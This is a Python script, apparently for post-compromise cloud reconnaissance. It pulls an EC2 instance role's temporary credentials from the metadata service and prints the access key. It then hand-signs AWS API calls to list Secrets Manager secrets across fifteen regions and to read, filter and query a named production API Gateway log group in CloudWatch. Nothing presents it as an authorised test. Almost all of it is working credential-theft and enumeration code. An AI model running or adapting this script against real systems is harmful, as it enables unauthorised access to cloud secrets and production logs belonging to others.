import json, urllib.request, urllib.error, hashlib, hmac, datetime, sys

META='http://169.254.169.254'
def mget(path, tok=None):
    req=urllib.request.Request(META+path)
    if tok: req.add_header('X-aws-ec2-metadata-token', tok)
    return urllib.request.urlopen(req, timeout=5).read().decode()
def creds():
    tok=urllib.request.urlopen(urllib.request.Request(META+'/latest/api/token', method='PUT', headers={'X-aws-ec2-metadata-token-ttl-seconds':'300'}), timeout=5).read().decode()
    role=mget('/latest/meta-data/iam/security-credentials/', tok).strip()
    j=json.loads(mget('/latest/meta-data/iam/security-credentials/'+role, tok))
    return j, role

j,role=creds()
AK,SK,TOK=j['AccessKeyId'],j['SecretAccessKey'],j['Token']
print('|ROLE', role, AK, '|EXP', j.get('Expiration'))

def _h(k,m): return hmac.new(k, m.encode(), hashlib.sha256).digest()
def call(service, region, method, url, body=b'', extra=None, timeout=30):
    if isinstance(body,str): body=body.encode()
    p=urllib.parse.urlsplit(url); host=p.netloc
    query=urllib.parse.urlencode(sorted(urllib.parse.parse_qsl(p.query, keep_blank_values=True)))
    uri=urllib.parse.quote(p.path or '/', safe='/-_.~')
    now=datetime.datetime.utcnow()
    amzdate=now.strftime('%Y%m%dT%H%M%SZ'); date=now.strftime('%Y%m%d')
    payload_hash=hashlib.sha256(body).hexdigest()
    hdrs={'host':host,'x-amz-date':amzdate,'x-amz-security-token':TOK}
    if 'content-type' not in (extra or {}):
        if service not in ('s3',): hdrs['content-type']='application/x-www-form-urlencoded; charset=utf-8'
    if extra:
        for k,v in extra.items(): hdrs[k.lower()]=v
    signed=';'.join(sorted(hdrs))
    canon_headers=''.join('%s:%s\n'%(k,hdrs[k].strip()) for k in sorted(hdrs))
    canon='\n'.join([method,uri,query,canon_headers,signed,payload_hash])
    scope='%s/%s/%s/aws4_request'%(date,region,service)
    sts='\n'.join(['AWS4-HMAC-SHA256',amzdate,scope,hashlib.sha256(canon.encode()).hexdigest()])
    k=_h(('AWS4'+SK).encode(),date); k=_h(k,region); k=_h(k,service); k=_h(k,'aws4_request')
    sig=hmac.new(k,sts.encode(),hashlib.sha256).hexdigest()
    auth='AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s'%(AK,scope,signed,sig)
    full=url.split('?')[0]+('?'+query if query else '')
    req=urllib.request.Request(full, data=(body if method!='GET' else None), method=method)
    for kk,vv in hdrs.items():
        if kk=='host': continue
        req.add_header(kk,vv)
    req.add_header('Authorization',auth)
    try:
        r=urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, str(e).encode()

def jc(service, region, target, body, ct='application/x-amz-json-1.1'):
    return call(service, region, 'POST', 'https://%s.%s.amazonaws.com/'%(service,region), json.dumps(body), {'content-type':ct,'x-amz-target':target})

st,data=call('sts','eu-west-1','POST','https://sts.eu-west-1.amazonaws.com/', 'Action=GetCallerIdentity&Version=2011-06-15', {'content-type':'application/x-www-form-urlencoded'})
print('|STS', st, data[:200].replace(b'\n',b' ').decode('utf8','replace'))

regions=['eu-west-1','us-east-1','us-east-2','us-west-1','us-west-2','eu-central-1','eu-west-2','eu-north-1','ap-southeast-1','ap-southeast-2','ap-northeast-1','ap-northeast-2','ap-south-1','ca-central-1','sa-east-1']
for reg in regions:
    st,data=jc('secretsmanager', reg, 'secretsmanager.ListSecrets', {'MaxResults':100})
    try:
        js=json.loads(data)
        names=[s.get('Name') for s in js.get('SecretList',[])]
        print('|LS',reg,st,'n=%d'%len(names), 'tok=%s'%('Y' if js.get('NextToken') else 'N'), ','.join(names)[:400])
    except Exception:
        print('|LS',reg,st,data[:180].decode('utf8','replace').replace('\n',' '))

# logs probes
grp='API-Gateway-Execution-Logs_g8lbzayo40/production'
st,data=jc('logs','eu-west-1','Logs_20140328.DescribeLogStreams', {'logGroupName':grp,'orderBy':'LastEventTime','descending':True,'limit':10})
try:
    js=json.loads(data); ss=js.get('logStreams',[])
    print('|STREAMS',st,len(ss),[ (s['logStreamName'], s.get('lastEventTimestamp')) for s in ss[:5]])
except Exception as e:
    print('|STREAMS',st,data[:200])
if ss:
    sn=ss[0]['logStreamName']
    st,data=jc('logs','eu-west-1','Logs_20140328.GetLogEvents', {'logGroupName':grp,'logStreamName':sn,'limit':20,'startFromHead':False})
    print('|GLE',st,len(data),data[:150].decode('utf8','replace').replace('\n',' '))
st,data=jc('logs','eu-west-1','Logs_20140328.FilterLogEvents', {'logGroupName':grp,'limit':10})
print('|FLE',st,len(data),data[:150].decode('utf8','replace').replace('\n',' '))
# StartQuery
import time
now=int(time.time()*1000)
st,data=jc('logs','eu-west-1','Logs_20140328.StartQuery', {'logGroupNames':[grp],'startTime':now-86400000*30,'endTime':now,'query':'fields @timestamp, @message | limit 5'})
print('|STARTQ',st,data[:200].decode('utf8','replace'))
print('|END')
